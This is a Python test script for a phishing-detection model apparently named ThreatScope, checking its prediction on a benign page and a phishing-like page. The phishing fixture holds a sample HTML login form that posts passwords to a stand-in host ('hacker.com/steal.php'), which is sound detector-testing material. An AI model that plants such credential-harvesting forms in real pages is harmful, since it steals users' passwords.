import sys
import os

# Add sandbox to path to import predict
sys.path.append(os.path.abspath('./sandbox'))
import predict

def test_model():
    print("--- ThreatScope ML Model Test ---")
    
    test_cases = [
        {
            "url": "https://www.google.com",
            "html": "<html><body><h1>Google Search</h1></body></html>",
            "redirects": 0,
            "expected": "Benign"
        },
        {
            "url": "http://verify-account-update-security-394.top/login.php",
            "html": '<html><body><form action="http://hacker.com/steal.php"><input type="password" name="pw"></form></body></html>',
            "redirects": 3,
            "expected": "Malicious/Phishing"
        }
    ]

    for case in test_cases:
        print(f"\n[TEST] URL: {case['url']}")
        result = predict.predict_threat(case['url'], case['html'], case['redirects'])
        print(f"Prediction: {result['prediction']}")
        print(f"Risk Score: {result['ml_score_100']}/100")
        print(f"Full Result: {result}")

if __name__ == "__main__":
    test_model()
